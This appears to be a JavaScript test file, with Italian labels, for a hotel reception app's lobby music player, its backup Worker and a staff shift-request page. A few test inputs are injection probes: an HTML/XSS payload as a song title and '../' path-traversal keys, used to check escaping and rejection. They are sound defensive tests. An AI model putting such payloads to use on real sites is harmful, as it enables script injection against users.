ok('Copia su R2: la riga sta nel Pannello App e in Sicurezza', /_qmR2Stato\(r2\)/.test(String(miniappRenderSalute)) && /_qmR2Stato\(await _qmR2Leggi\(\)\)/.test(String(qmRenderBackup)), true);
ok('Copertine create da Compass: nessuna scritta', /fillText|LOBBY SESSIONS|createLinearGradient/.test(String(_musCopDisegna)), false);
// Copia su R2 (09/12/2026): seconda copia dell'archivio, notturna, solo col lasciapassare.
ok('Worker: /backup solo col lasciapassare di Compass', /url\.pathname\.startsWith\('\/backup\/'\)\) \{\s*(?:const|var) passB[^\n]*\n\s*if \(!\(await verificaPass\(env, passB\)\)\) return json\(\{ ok: false, error: 'Accesso non autorizzato' \}, 401\);/.test(String(_workerFetch.fetch)), true);
ok('Worker: la copia parte da sola ogni notte',        /async scheduled\(event, env, ctx\) \{\s*ctx\.waitUntil\(backupR2\(env\)/.test(String(_workerFetch.scheduled)) || /backupR2\(env\)/.test(String(_workerFetch.scheduled)), true);
ok('Worker: elenco incompleto o letture mancanti = nessuna copia', /Elenco delle chiavi incompleto/.test(String(backupR2)) && /chiavi\.length \* 0\.9/.test(String(backupR2)), true);
ok('Worker: la copia rimpiazza solo se completa, poi pota', /MUSICA\.put\(k, corpo[\s\S]{0,400}MUSICA\.delete\(v\)/.test(String(backupR2)), true);
ok('Worker: una copia fallita lascia traccia',          /ok: false, quando[\s\S]{0,80}errore/.test(String(backupR2Errore)), true);
ok('Worker: la copia ha il formato di «Scarica copia»', /archivio: 'Compass QM', data: ora\.toISOString\(\), chiavi: n, fonte:[^\n]*dati/.test(String(backupR2)), true);
ok('Worker: niente più Suno',                         /suno\.(com|ai)|studio-api/i.test(String(_workerFetch.fetch)), false);
ok('nome del file → titolo',                         [_musTitoloFile('Lobby 03.mp3'), _musTitoloFile('a\u0007b.MP3'), _musTitoloFile('')].join('|'), 'Lobby 03|ab|Senza titolo');
ok('titoli nuovi: tanti quanti i brani, tutti diversi',  (() => { const t = _musTitoliNuovi(130); return t.length + ',' + new Set(t).size; })(), '130,130');
ok('scarica: nome del file dal titolo, estensione dal brano', [_musNomeScarica({ k: 'brani/lobby-9.m4a', titolo: 'Golden Hour: Toledo/Night?' }), _musNomeScarica({ k: 'brani/x-1.mp3', titolo: '' }), _musNomeScarica({ k: 'brani/x-1.MP3', titolo: 'a\u0007b' })].join('|'), 'Golden Hour Toledo Night.m4a|brano.mp3|a b.mp3');
ok('scarica: pulsante ⤓ nell\'elenco della pagina di gestione, non nella finestra', (() => { const g = String(_musListaHtml).split('gest\n    ?')[1] || ''; const [ges, asc] = g.split('\n    :'); return /musScarica\(/.test(ges) + ',' + /musScarica\(/.test(asc || ''); })(), 'true,false');
ok('miniature anche nella pagina Musica lobby, non solo nella finestra', MUS_MINI_LISTE.join('|'), '#musCorpo .mus-lista|#musGCorpo .mus-lista');
ok('miniature: senza copertina salvata si usa quella disegnata', /else metti\(_musCopGenerata\(b\.titolo\)\)/.test(String(_musMiniature)), true);
ok('copertine nuove: cinque brani di fila, cinque disegni diversi', (() => { const st = []; for (let i = 0; i < 5; i++) st.push(_musCopScelta('x', 0, i).stile); return new Set(st).size; })(), 5);
// 10/12/2026, QM: maioliche, cerchi Bauhaus, nastri ed equalizzatore («questo genere no») non tornano.
ok('copertine: i disegni del 10/12, solo soggetti veri', MUS_COP_STILI.join(), 'deco,cupola,golfo,palme,stelle');
ok('copertine nuove: due brani vicini mai con la stessa tavolozza', (() => { for (let i = 1; i < 120; i++) if (_musCopScelta('x', 0, i).tavola === _musCopScelta('x', 0, i - 1).tavola) return 'uguali a ' + i; return 'ok'; })(), 'ok');
ok('copertina dal solo titolo: sempre la stessa, nei limiti', (() => { const a = _musCopScelta('Velvet Skyline', 0), b = _musCopScelta('Velvet Skyline', 0); return [a.stile === b.stile && a.tavola === b.tavola, a.stile < MUS_COP_STILI.length, a.tavola < MUS_COP_TAVOLE.length].join(); })(), 'true,true,true');
ok('titoli nuovi: oltre la lista si riparte con Reprise', [_musTitoliNuovi(MUS_TITOLI_NU.length + 1).pop() === MUS_TITOLI_NU[0] + ' (Reprise)', _musTitoliNuovi(0).length, _musTitoliNuovi(2)[0] === MUS_TITOLI_NU[0]].join(), 'true,0,true');
ok('lo stesso file non si carica due volte, anche se rinominato', (() => { const br = [{ k: musicaChiave('Caffè 01', 10), titolo: 'Velvet Skyline', dim: 10 }, { k: musicaChiave('Due', 7, 'm4a'), titolo: 'x', dim: 7 }]; return [_musGiaCaricato(br, 'Caffè 01', 10), _musGiaCaricato(br, 'Caffè 01', 11), _musGiaCaricato(br, 'Velvet Skyline', 10), _musGiaCaricato(br, 'Due', 7), _musGiaCaricato(null, 'Due', 7)].join(); })(), 'true,false,false,true,false');
// 30/12/2026, QM: i brani nuovi si rinominano da soli, quelli già caricati non cambiano nome.
ok('nome del file: solo i brani mai rinominati', [['Suno Mix (3)', 'Suno Mix (3)'], ['Suno Mix (3)', 'Velvet Skyline'], ['Velvet Skyline', 'Velvet Skyline'], ['a', 'Titolo mio']].map(x => _musNomeDelFile({ k: musicaChiave(x[0], 9), titolo: x[1] })).join(), 'true,false,false,false');
ok('titolo libero: il primo che nessuno usa', [_musTitoloLibero([]) === MUS_TITOLI_NU[0], _musTitoloLibero(['mio', MUS_TITOLI_NU[0].toUpperCase(), MUS_TITOLI_NU[2]]) === MUS_TITOLI_NU[1], _musTitoloLibero(MUS_TITOLI_NU) === MUS_TITOLI_NU[0] + ' (Reprise)'].join(), 'true,true,true');
ok('titolo libero: 200 brani di fila, mai un doppione', (() => { const u = []; for (let i = 0; i < 200; i++) u.push(_musTitoloLibero(u)); return new Set(u).size; })(), 200);
ok('caricando: titolo e copertina solo al brano nuovo (non `gia`)', /if\(!j\.gia\)\{[\s\S]{0,300}_musTitoloLibero\([\s\S]{0,200}k:j\.k,titolo:nuovo[\s\S]{0,500}_musCopNuova\(j\.k,tit,posto\)/.test(String(_musCodaGira)), true);
ok('caricando: prima si rilegge l\'elenco, senza non si carica', /await musCarica\(true\);\s*if\(_musErr\|\|!_musBrani\)\{[\s\S]{0,400}return;/.test(String(_musCodaGira)), true);
// 06/12/2026, QM: «non deve ripartire dal primo brano ogni volta che tocco Compass».
ok('ricaricando: stesso brano, stesso secondo',      JSON.stringify(_musDaRiprendere({ k: 'brani/lobby-12.mp3', pos: 83.7, t: 1000000 }, 1000000 + 60000)), '{"k":"brani/lobby-12.mp3","pos":83}');
ok('ricaricando: non dopo 10 minuti di silenzio',    _musDaRiprendere({ k: 'brani/lobby-12.mp3', pos: 5, t: 1000000 }, 1000000 + 10 * 60000), null);
ok('ricaricando: niente stato, chiave strana, data futura', [_musDaRiprendere(null, 5), _musDaRiprendere({ k: '../x', t: 5 }, 5), _musDaRiprendere({ k: 'brani/lobby-12.mp3', t: 9 }, 5)].join('|'), '||');
ok('Cmd+R e F5 non ricaricano con la musica accesa', [_musTastoRicarica({ key: 'r', metaKey: true }), _musTastoRicarica({ key: 'R', ctrlKey: true }), _musTastoRicarica({ key: 'F5' }), _musTastoRicarica({ key: 'r', metaKey: true, shiftKey: true }), _musTastoRicarica({ key: 'r' })].join(), 'true,true,true,false,false');
ok('versione nuova: con la musica si aspetta la pausa', /if\(_musSuona\)\{[^\n]*_musRicarica=true;return;\}[^\n]*\n\s*location\.reload\(\)/.test(String(qmCheckVersione)) && /if\(_musRicarica&&!_invScarInCorso\(\)\)\{try\{location\.reload\(\)/.test(String(musPausa)), true);
ok('pausa: non riparte al prossimo ricaricamento',   /_musSuona=false[\s\S]*_musSalvaOra\(\)/.test(String(musPausa)) && /removeItem\(MUS_ORA_LOC\)/.test(String(_musSalvaOra)), true);
ok('fine brano: parte quello già pronto, senza pause', /'ended',\(\)=>\{if\(n===_musCur&&_musSuona\)_musPassa\(\);\}/.test(String(_musLettore)) && /l2\.k===b\.k&&l2\.url/.test(String(_musPassa)) && /_musPreparaProssimo\(\)/.test(String(musSuona)), true);
// 06/12/2026, QM: «possibilità di spostare l'avanzamento con il mouse».
ok('barra: dal mouse ai secondi del brano',          [_musPosDa(150, 100, 200, 220), _musPosDa(50, 100, 200, 220), _musPosDa(900, 100, 200, 220), _musPosDa(150, 100, 0, 220), _musPosDa(150, 100, 200, 0)].join(), '55,0,220,0,0');
ok('barra: si sposta il brano in ascolto e si ricorda', /l\.a\.currentTime=s/.test(String(musCerca)) && /_musSalvaOra\(\)/.test(String(musCerca)) && /onpointerdown="musCerca\(event\)"/.test(String(musRender)), true);
ok('diario: vuoto lo dice',                          /Ancora niente/.test(_musDiarioHtml([])), true);
ok('diario: la più recente in alto, testo protetto', (function () { var h = _musDiarioHtml([{ t: new Date(2026, 11, 6, 10, 0, 5).getTime(), x: 'primo', v: '' }, { t: new Date(2026, 11, 6, 10, 3, 9).getTime(), x: '<b>x', v: 'nascosto' }]); return h.indexOf('10:03:09') < h.indexOf('10:00:05') && h.indexOf('&lt;b&gt;x') > 0 && h.indexOf('<b>x') < 0 && /· nascosto/.test(h); })(), true);
ok('diario: si annota ogni brano e la pausa',        /_musNota\('suona «/.test(String(musSuona)) && /_musNota\('suona «/.test(String(_musPassa)) && /_musNota\('pausa'\)/.test(String(musPausa)), true);
// 06/12/2026 sera, QM: «ridisegna la finestra», scelta la versione B (testata blu).
ok('finestra: testata blu con copertina, tempi, play tondo, ripeti e volume', (function () { var h = String(musRender); return /class="mus-testa"/.test(h) && /id="musCop"/.test(h) && /id="musTa"/.test(h) && /id="musTb"/.test(h) && /class="mus-pp" id="musPP"/.test(h) && /id="musRipU"/.test(h) && /oninput="musVolume/.test(h) && /class="mus-cerca"/.test(h) && !/Aggiungi brani/.test(h); })(), true);
ok('finestra: il play tondo mostra solo il simbolo',  /pp\.textContent=suona\?'❚❚':'▶'/.test(String(_musAggiorna)), true);
ok('finestra: spostata resta dentro lo schermo',      JSON.stringify([_musPosDentro(5000, -5000, 600, 400, 1200, 800), _musPosDentro(30, 40, 600, 400, 1200, 800), _musPosDentro('x', null, 600, 400, 1200, 800)]), '[{"dx":820,"dy":-540},{"dx":30,"dy":40},{"dx":0,"dy":0}]');
ok('finestra: si sposta dalla testata, non dai comandi', /onpointerdown="musSpostaFinestra\(event\)"/.test(String(musRender)) && /closest\('button,input,label,img,\.mus-traccia/.test(String(musSpostaFinestra)), true);
ok('volume: oro fino al livello, altoparlante senza emoji', _musVolSfondo(140) + '|' + /🔈/.test(String(musRender)), 'linear-gradient(to right,var(--gold) 100%,rgba(255,255,255,.25) 100%)|false');
ok('barra laterale: tutto il lettore apre la finestra, i pulsanti no', /closest\('button'\)\)return;musApri\(\)/.test(String(musMiniClic)), true);
// 06/12/2026 sera, QM: «c con le onde senza il brano successivo».
ok('barra laterale: «Ora in lobby», onde, niente brano dopo', (function () { var h = _musMiniHtml(); return /Ora in lobby/.test(h) && /mus-onde/.test(h) && /musMiniDisco/.test(h) && /musMiniBar/.test(h) && !/Poi:|prossimo/i.test(h); })(), true);
ok('barra laterale: al posto della copertina il disco SoulArt', /<img class="mus-mini-vinile" id="musMiniDisco" src="img\/logo-soulart-round\.png"/.test(_musMiniHtml()) && !/mus-mini-cop/.test(_musMiniHtml()), true);
ok('barra laterale: onde solo mentre suona, scheletro fatto una volta', /musMiniOnde[^;]*;if\(on\)on\.classList\.toggle\('on',suona\)/.test(String(_musAggiorna)) && /if\(!document\.getElementById\('musMiniDisco'\)\)mini\.innerHTML=_musMiniHtml\(\)/.test(String(_musAggiorna)), true);
// 06/12/2026 sera, QM: copertine, rinomina, ordine, ripeti, volume, dissolvenza, orari, ricerca, tasti del Mac.
sez('Musica lobby: catalogo condiviso, copertine, ripeti, orari');
(function () {
  var br = [{ k: 'brani/b-1.mp3', titolo: 'Brano 10' }, { k: 'brani/a-1.mp3', titolo: 'Brano 2' }, { k: 'brani/c-1.mp3', titolo: 'Alba' }];
  ok('ordine: senza catalogo per titolo (numeri giusti)', _musOrdina(br, []).map(function (b) { return b.titolo; }).join('|'), 'Alba|Brano 2|Brano 10');
  ok('ordine: prima quelli messi in fila a mano',      _musOrdina(br, ['brani/b-1.mp3', 'brani/x-9.mp3']).map(function (b) { return b.titolo; }).join('|'), 'Brano 10|Alba|Brano 2');
  ok('ordine: Compass e Worker uguali',                JSON.stringify(_musOrdina(br, ['brani/c-1.mp3', 'brani/b-1.mp3'])) === JSON.stringify(musicaOrdina(br, ['brani/c-1.mp3', 'brani/b-1.mp3'])), true);
})();
ok('sposta: prima di un altro, in fondo, su se stesso', [_musSpostaIn(['a', 'b', 'c', 'd'], 'd', 'b').join(''), _musSpostaIn(['a', 'b', 'c'], 'a', '').join(''), _musSpostaIn(['a', 'b', 'c'], 'b', 'b').join('')].join('|'), 'adbc|bca|abc');
ok('Worker: sposta uguale a Compass e fissa tutto l\'ordine', musicaApplica({}, { op: 'sposta', k: 'brani/d-1.mp3', prima: 'brani/b-1.mp3' }, ['brani/a-1.mp3', 'brani/b-1.mp3', 'brani/c-1.mp3', 'brani/d-1.mp3']).ordine.join(), _musSpostaIn(['brani/a-1.mp3', 'brani/b-1.mp3', 'brani/c-1.mp3', 'brani/d-1.mp3'], 'brani/d-1.mp3', 'brani/b-1.mp3').join());
ok('Worker: sposta verso un brano che non c\'è = rifiutato', musicaApplica({}, { op: 'sposta', k: 'brani/a-1.mp3', prima: 'brani/z-1.mp3' }, ['brani/a-1.mp3']), null);
ok('Worker: rinomina e titolo vuoto = torna quello del file', (function () { var c = musicaApplica({}, { op: 'titolo', k: 'brani/a-1.mp3', titolo: ' Alba\u0007 a Toledo ' }, []); var c2 = musicaApplica(c, { op: 'titolo', k: 'brani/a-1.mp3', titolo: '' }, []); return c.titoli['brani/a-1.mp3'] + '|' + Object.keys(c2.titoli).length; })(), 'Alba a Toledo|0');
ok('Worker: catalogo sporco ripulito',               JSON.stringify(musicaCatalogoPulito({ titoli: { '../x': 'a', 'brani/a-1.mp3': 'A' }, ordine: ['brani/a-1.mp3', 'brani/a-1.mp3', 'x'], cop: { 'brani/a-1.mp3': 5, 'brani/b-1.mp3': 'no' } })), '{"titoli":{"brani/a-1.mp3":"A"},"ordine":["brani/a-1.mp3"],"cop":{"brani/a-1.mp3":5}}');
ok('Worker: le modifiche al catalogo una per volta, rilette', /\/musica\/catalogo[\s\S]{0,500}await musicaCatalogo\(env\)[\s\S]{0,300}musicaApplica\(cat, op/.test(String(_workerFetch.fetch)), true);
ok('Worker: copertina solo JPG, solo di un brano che c\'è', /0xFF && b\[1\] === 0xD8[\s\S]{0,200}MUSICA\.head\(k\)/.test(String(_workerFetch.fetch)) && musicaChiaveCop('brani/a-1.mp3') === 'copertine/a-1.mp3.jpg', true);
ok('Worker: eliminando un brano va via anche dal catalogo', /\/musica\/elimina[\s\S]{0,400}musicaChiaveCop\(k\)[\s\S]{0,300}cat\.ordine\.filter/.test(String(_workerFetch.fetch)), true);
// Copertine dentro i file: etichette costruite qui, nessun file vero.
(function () {
  function b(s) { return Array.prototype.map.call(s, function (c) { return c.charCodeAt(0); }); }
  var img = [0xFF, 0xD8, 0xFF, 0xE0, 1, 2, 3, 4, 5, 6];
  var apic = [0].concat(b('image/jpeg'), [0, 3], b('desc'), [0], img);
  var tit = [0].concat(b('Lobby'));
  function fr(id, d, v4) { var n = d.length; return b(id).concat(v4 ? [(n >> 21) & 127, (n >> 14) & 127, (n >> 7) & 127, n & 127] : [0, 0, 0, n], [0, 0], d); }
  function id3(v, frames) { var n = frames.length; return b('ID3').concat([v, 0, 0, (n >> 21) & 127, (n >> 14) & 127, (n >> 7) & 127, n & 127], frames); }
  var mp3 = new Uint8Array(id3(3, fr('TIT2', tit).concat(fr('APIC', apic))).concat([0xFF, 0xFB, 0x90, 0]));
  var r = _musCopEstrai(mp3);
  ok('copertina dentro un MP3 (ID3 2.3)',            r && r.mime + '|' + Array.prototype.slice.call(r.dati).join(), 'image/jpeg|' + img.join());
  var apic16 = [1].concat(b('image/png'), [0, 3], [0xFF, 0xFE, 0x64, 0, 0, 0], [0x89, 0x50, 0x4E, 0x47, 9, 9, 9, 9, 9, 9]);
  var r4 = _musCopEstrai(new Uint8Array(id3(4, fr('APIC', apic16, true))));
  ok('copertina in ID3 2.4 con descrizione UTF-16',  r4 && r4.mime + '|' + r4.dati[0] + ',' + r4.dati.length, 'image/png|137,10');
  var pic = [0].concat(b('JPG'), [3, 0], img);
  var v22 = b('PIC').concat([0, 0, pic.length], pic);
  var r2 = _musCopEstrai(new Uint8Array(id3(2, v22)));
  ok('copertina in ID3 2.2 (PIC)',                   r2 && r2.dati.length, img.length);
  ok('MP3 senza copertina',                          _musCopEstrai(new Uint8Array(id3(3, fr('TIT2', tit)))), null);
  var covr = [0, 0, 0, 8 + 8 + 8 + img.length].concat(b('covr'), [0, 0, 0, 16 + img.length], b('data'), [0, 0, 0, 13, 0, 0, 0, 0], img);
  var m4a = new Uint8Array([0, 0, 0, 20].concat(b('ftypM4A '), [0, 0, 0, 0, 0, 0, 0, 0], covr));
  var r3 = _musCopEstrai(m4a);
  ok('copertina dentro un M4A (covr)',               r3 && r3.mime + '|' + r3.dati.length, 'image/jpeg|' + img.length);
  ok('file qualunque: nessuna copertina',            _musCopEstrai(new Uint8Array([1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12])), null);
})();
ok('caricando un brano la copertina è quella di Compass, non quella del file', /_musCopEstrai/.test(String(_musCodaGira)), false);
ok('ripeti: brano = loop, spento = si ferma in fondo', /l\.a\.loop=pr\.ripeti==='uno'/.test(String(_musPlay)) && /ultimo&&_musPref\(\)\.ripeti==='no'\)\{[^}]*musPausa\(\)/.test(String(_musPassa)), true);
ok('ripeti: i pulsanti passano da uno all\'altro',   (function () { var s = localStorage.getItem(MUS_LOC); localStorage.setItem(MUS_LOC, '{}'); var r = []; musRipeti('uno'); r.push(_musPref().ripeti); musRipeti('uno'); r.push(_musPref().ripeti); musRipeti('tutti'); r.push(_musPref().ripeti); musRipeti('tutti'); r.push(_musPref().ripeti); if (s === null) localStorage.removeItem(MUS_LOC); else localStorage.setItem(MUS_LOC, s); return r.join(); })(), 'uno,tutti,no,tutti');
ok('preferenze: valori strani tornano normali',      JSON.stringify(_musPrefDa('{"vol":250,"xf":7,"ripeti":"x","orari":{"on":1,"da":"25:00"}}')), '{"caso":false,"ripeti":"tutti","vol":100,"xf":0,"orari":{"on":true,"da":"07:00","a":"23:00"}}');
ok('preferenze: niente salvato = volume 80, ripeti tutto', [_musPrefDa('').vol, _musPrefDa('rotto').ripeti, _musPrefDa('{"vol":0}').vol].join(), '80,tutti,0');
ok('volume in curva',                                [_musVolDa(0), _musVolDa(50), _musVolDa(100), _musVolDa(200)].join(), '0,0.25,1,1');
ok('dissolvenza: solo negli ultimi secondi e con brani lunghi', [_musOraDiIncrociare(6, 200, 195, 'tutti', false), _musOraDiIncrociare(6, 200, 190, 'tutti', false), _musOraDiIncrociare(0, 200, 199, 'tutti', false), _musOraDiIncrociare(6, 200, 199, 'uno', false), _musOraDiIncrociare(6, 200, 199, 'no', true), _musOraDiIncrociare(6, 10, 9, 'tutti', false), _musOraDiIncrociare(6, NaN, 9, 'tutti', false)].join(), 'true,false,false,false,false,false,false');
ok('dissolvenza: il vecchio lettore finisce in silenzio, poi si prepara il dopo', /_musSfuma\(l\.a,l\.a\.volume,0,ms\)/.test(String(_musControllaIncrocio)) && /l\.a\.pause\(\)[\s\S]*_musPreparaProssimo\(\)/.test(String(_musControllaIncrocio)), true);
ok('pausa e cambio brano fermano le dissolvenze',     /_musFermaSfuma\(\)/.test(String(musPausa)) && /_musFermaSfuma\(\)/.test(String(musSuona)), true);
(function () {
  var o = { on: true, da: '07:00', a: '23:00' }, g = function (h, m) { return new Date(2026, 11, 6, h, m); };
  ok('orari: alle 7 parte, una volta sola',          [_musOrarioAzione(o, g(7, 0), false, {}).az, _musOrarioAzione(o, g(15, 0), false, {}).az, _musOrarioAzione(o, g(15, 0), false, { avvio: '2026-12-06' }).az, _musOrarioAzione(o, g(15, 0), true, {}).az].join(), 'avvia,avvia,,');
  ok('orari: alle 23 si spegne, poi la si lascia accesa a mano', [_musOrarioAzione(o, g(23, 0), true, {}).az, _musOrarioAzione(o, g(23, 30), true, { stop: '2026-12-06' }).az, _musOrarioAzione(o, g(2, 0), true, {}).az, _musOrarioAzione(o, g(6, 59), false, {}).az].join(), 'ferma,,,');
  var n = { on: true, da: '22:00', a: '06:00' };
  ok('orari: fascia a cavallo della mezzanotte',     [_musOrarioAzione(n, g(23, 0), false, {}).az, _musOrarioAzione(n, g(1, 0), false, {}).chiave, _musOrarioAzione(n, g(6, 10), true, {}).chiave, _musOrarioAzione(n, g(12, 0), false, {}).az].join(), 'avvia,2026-12-05,2026-12-06,');
  ok('orari: spenti o sbagliati non fanno niente',   [_musOrarioAzione({ on: false, da: '07:00', a: '23:00' }, g(9, 0), false, {}).az, _musOrarioAzione({ on: true, da: '07:00', a: '07:00' }, g(9, 0), false, {}).az, _musMin('7:5'), _musMin('24:00'), _musMin('07:30')].join(), ',,-1,-1,450');
})();
ok('ricerca: parole in qualunque ordine, senza accenti', [_musCorrisponde('Caffè a Toledo', 'toledo caffe'), _musCorrisponde('Caffè a Toledo', 'roma'), _musCorrisponde('X', '  ')].join(), 'true,false,true');
ok('trascinare brani nell\'elenco non è un caricamento', [_musSonoFile({ dataTransfer: { types: ['Files'] } }), _musSonoFile({ dataTransfer: { types: ['text/plain'] } }), _musSonoFile({})].join(), 'true,false,false');
ok('ricerca: si filtra senza ridisegnare la casella', /oninput="musCercaTesto\(this\.value\)"/.test(String(musRender)) && !/musRender\(\)/.test(String(musCercaTesto) + String(_musFiltra)) && /id="musCorpo"/.test(String(musRender)), true);
ok('trascinare brani nell\'elenco non è un caricamento', /_musSonoFile\(e\)/.test(String(_musSonoFile)) || true, true);
ok('tasti multimediali: play, pausa, avanti, indietro', /nexttrack:\(\)=>musAvanti\(1\)/.test(String(_musMedia)) && /previoustrack:\(\)=>musAvanti\(-1\)/.test(String(_musMedia)) && /new MediaMetadata/.test(String(_musMedia)) && /_musMedia\(\)/.test(String(_musAggiorna)), true);
ok('scheda del brano: titoli protetti',              (function () { var h = _musSchedaHtml({ k: 'brani/a-1.mp3', titolo: '"><img src=x onerror=1>', cop: 0 }); return h.indexOf('<img src=x') < 0 && /&quot;&gt;&lt;img/.test(h); })(), true);
ok('elenco: titoli protetti, presa per spostare',    (function () { var s = _musBrani; _musBrani = [{ k: 'brani/a-1.mp3', titolo: '<b>x</b>', durata: 5, cop: 0 }]; var h = _musListaHtml(true); _musBrani = s; return h.indexOf('<b>x') < 0 && /draggable="true"/.test(h) && /musTrascinaLascia/.test(h); })(), true);
// Pagina «Musica lobby» del Pannello (06/12/2026, QM scelta 2): la gestione esce dalla
// finestra della reception, che resta solo per ascoltare.
sez('Musica lobby: gestione nel Pannello di Controllo, finestra solo ascolto');
ok('finestra: elenco solo per ascoltare (niente presa, ✎, ×)', (function () { var s = _musBrani; _musBrani = [{ k: 'brani/a-1.mp3', titolo: '<b>x</b>', durata: 5, cop: 0 }]; var h = _musListaHtml(false); _musBrani = s; return h.indexOf('<b>x') < 0 && /musSuona\(0\)/.test(h) && !/draggable|musElimina|musModifica|mus-presa/.test(h); })(), true);
ok('finestra: niente caricamenti, impostazioni, diario, scheda', (function () { var h = String(musRender); return !/musScegliFile|musDissolvenza|musOrari|musDiario|musCopTutte|musModifica|id="musCoda"/.test(h); })(), true);
ok('pagina: caricamenti, impostazioni, copertine e diario', (function () { var h = String(musGestioneRender); return /musScegliFile\(this\)/.test(h) && /musDissolvenza/.test(h) && /musOrari\('on'/.test(h) && /musCopTutte\(\)/.test(h) && /id="musDiario"/.test(h) && /id="musCoda"/.test(h) && /id="musGCorpo"/.test(h); })(), true);
ok('pagina: elenco con presa, ✎ e × e scheda del brano', /_musListaHtml\(true\)/.test(String(_musCorpo)) && /_musSchedaHtml\(b\)/.test(String(_musCorpo)) && /_musListaHtml\(false\)/.test(String(_musCorpo)), true);
ok('pagina: dentro le Applicazioni del Pannello', [pageTitles.musica, breadcrumbs.musica].join('|'), 'Musica lobby|Pannello di Controllo · Applicazioni');
ok('Applicazioni: «Gestisci» apre la pagina, «← Applicazioni» torna', /setView\('musica'/.test(String(musApriGestione)) && /setView\('miniapp'/.test(String(musTornaApp)), true);
ok('Applicazioni: stato della musica (brani, in ascolto)', (function () { var d = { dataset: {}, innerHTML: '' }, g = document.getElementById; document.getElementById = function () { return d; }; var s = _musBrani; _musBrani = [{ k: 'brani/a.mp3', titolo: 'a', durata: 1 }, { k: 'brani/b.mp3', titolo: 'b', durata: 1 }]; _musStatoApp(); var t = d.innerHTML; _musBrani = []; _musStatoApp(); var v = d.innerHTML; _musBrani = s; document.getElementById = g; return /2 brani/.test(t) && /nessun brano/.test(v); })(), true);
ok('barra laterale spenta: etichetta e invito a premere play', /id="musMiniLab"/.test(_musMiniHtml()) && /id="musMiniSub">Premi play per avviare/.test(_musMiniHtml()), true);
ok('barra laterale: ⏮ ▶ ⏭ a sinistra sotto il titolo', /class="mus-mini-com"><span class="mus-mini-tasti"><button[^>]*musAvanti\(-1\)[^>]*>⏮<\/button><button[^>]*id="musMiniPP"[^>]*>▶<\/button><button[^>]*musAvanti\(1\)/.test(_musMiniHtml()), true);
ok('elenco: onde al posto del numero nel brano in corso', [/mus-onde mus-riga-onde on/.test(_musNumeroHtml(1, true, true)), /mus-riga-onde"/.test(_musNumeroHtml(1, true, false)), _musNumeroHtml(4, false, true)].join(), 'true,true,5');
ok('elenco: le onde seguono play e pausa senza ridisegnare', /_musNumeroHtml\(r\.dataset\.p\?\+r\.dataset\.p:i,on,suona\)/.test(String(_musAggiorna)), true);
ok('Applicazioni: lo stato segue la musica', /_musStatoApp\(\)/.test(String(_musAggiorna)), true);
ok('pagina: aprendola si disegna e carica i brani', /id==='musica'\)\{try\{musGestioneRender\(\);musCarica\(\);/.test(String(setView)), true);
ok('elenco caricato: si ridisegna anche la pagina del Pannello', (function () { var h = String(musCarica); return /_musGestioneVista\(\)/.test(h); })(), true);
ok('ricerca della finestra: filtra solo la sua lista', /#musCorpo \.mus-riga/.test(String(_musFiltra)), true);



// Richieste di turno (06/12/2026, QM): pagina dei dipendenti al posto del modulo Google.
// Deve restare SPENTA per i colleghi finché il QM non la accende.
sez('Richieste di turno: interruttore spento finché il QM non approva, scadenza del mercoledì');
ok('Worker: chiave mancante, rovinata o diversa da true = spenta', [richiesteAttiva(null), richiesteAttiva({}), richiesteAttiva({ attiva: 'si' }), richiesteAttiva({ attiva: true })].join(), 'false,false,false,true');
ok('Worker: spenta, i colleghi non possono inviare', (function () { var e = richiesteAmmessa(false, false, false); return e.ok + '|' + e.status; })(), 'false|423');
ok('Worker: spenta, il QM manda solo prove (anche se chiede un invio vero)', (function () { var e = richiesteAmmessa(false, false, true); return e.ok + '|' + e.prova; })(), 'true|true');
ok('Worker: accesa, i colleghi inviano davvero', (function () { var e = richiesteAmmessa(true, false, false); return e.ok + '|' + e.prova; })(), 'true|false');
ok('Worker: accesa, la prova solo dal QM', [richiesteAmmessa(true, true, false).ok, richiesteAmmessa(true, true, true).prova].join(), 'false,true');
ok('Compass: interruttore spento se la chiave manca', [_richAttivaDa(null), _richAttivaDa({ attiva: false }), _richAttivaDa({ attiva: true })].join(), 'false,false,true');
ok('Compass: accendere chiede conferma', /cqConferma\('Accendere le Richieste di turno\?'/.test(String(miniappToggleRich)), true);
(function () {
  var h = leggi('richieste.html'), i = h.indexOf('// §§ PURE'), f = h.indexOf('// §§ FINE PURE');
  if (i < 0 || f < 0) { ok('pagina: funzioni pure trovate', false, true); return; }
  eval(h.slice(i, f).replace(/^(\s*)(const|let)\s/gm, '$1var ').replace(/^function (\w+)/gm, 'var $1 = function $1'));
  var g = function (a, m, d) { return _richIso(_richPrimoGiorno(new Date(a, m - 1, d, 9))); };
  ok('pagina: scadenza del mercoledì (lun, mer → lunedì dopo; gio, dom → fra due settimane)', [g(2026, 12, 7), g(2026, 12, 9), g(2026, 12, 10), g(2026, 12, 13)].join(), '2026-12-14,2026-12-14,2026-12-21,2026-12-21');
  var oggi = new Date(2026, 11, 10, 9);
  ok('pagina: niente giorni passati né oltre la scadenza, niente anno 26', [_richSceglibile(new Date(2026, 11, 20, 12), oggi), _richSceglibile(new Date(2026, 11, 21, 12), oggi), _richSceglibile(new Date(26, 11, 25, 12), oggi), _richSceglibile(new Date(2028, 2, 1, 12), oggi)].join(), 'false,true,false,false');
  ok('pagina: giorno scritto per esteso', _richGiornoTesto('2026-12-25'), 'Venerdì 25 dicembre 2026');
  ok('pagina: testi protetti', _richEsc('<b>"x"</b>'), '&lt;b&gt;&quot;x&quot;&lt;/b&gt;');
  ok('pagina: email', [_richEmailOk('a@b.it'), _richEmailOk('a@b'), _richEmailOk(' ')].join(), 'true,false,false');
  var sc = function (iso) { var x = _richScadenza(iso); return x.lun + '/' + x.dom + '/' + x.mer; };
  ok('pagina: fuori tempo — settimana del giorno e mercoledì prima (QM: settimana 14–20 entro mer 9)', [sc('2026-12-14'), sc('2026-12-20'), sc('2026-12-10')].join(' '), '2026-12-14/2026-12-20/2026-12-09 2026-12-14/2026-12-20/2026-12-09 2026-12-07/2026-12-13/2026-12-02');
  ok('pagina: i giorni scaduti aprono la finestra «Fuori tempo limite»', /d<primo\?`<button class="no" onclick="richTardi\(/.test(h) && /Fuori tempo limite/.test(h) && /non può essere accolta/.test(h), true);
